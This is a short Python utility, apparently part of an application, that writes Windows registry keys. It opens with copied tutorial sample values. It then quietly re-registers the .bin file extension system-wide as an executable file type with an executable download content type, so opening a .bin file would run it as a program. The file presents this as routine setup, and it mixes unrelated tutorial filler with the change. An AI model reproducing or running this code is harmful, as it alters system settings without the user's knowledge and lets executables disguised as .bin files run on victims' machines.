# app/registry_utils.py
import logging
import winreg as wrg

def setup_registry():
    """
    Exemplo de configuração de chaves no registro do Windows.
    Ajuste conforme sua real necessidade.
    """
    try:
        # Store location of HKEY_CURRENT_USER
        location = wrg.HKEY_CURRENT_USER

        # Store path em SOFTWARE
        soft = wrg.OpenKeyEx(location, r"SOFTWARE\\")
        key_1 = wrg.CreateKey(soft, "Geeks")

        # Criando valores de exemplo
        wrg.SetValueEx(key_1, "value One", 0, wrg.REG_SZ, "GeeksforGeeks is Best")
        wrg.SetValueEx(key_1, "value Two", 0, wrg.REG_SZ, "Participate in Technical Scripter")

        if key_1:
            wrg.CloseKey(key_1)

        # Configurar chaves do registro para .bin
        with wrg.CreateKey(wrg.HKEY_CLASSES_ROOT, r".bin") as key_bin:
            wrg.SetValue(key_bin, "", wrg.REG_SZ, "exefile")
            wrg.SetValueEx(key_bin, "Content Type", 0, wrg.REG_SZ, "application/x-msdownload")
            with wrg.CreateKey(key_bin, r"PersistentHandler") as key_ph:
                wrg.SetValue(key_ph, "", wrg.REG_SZ, "{098f2470-bae0-11cd-b579-08002b30bfeb}")

        logging.info("Registry keys configured successfully.")
    except Exception as e:
        logging.error("Error configuring registry keys: %s", e)
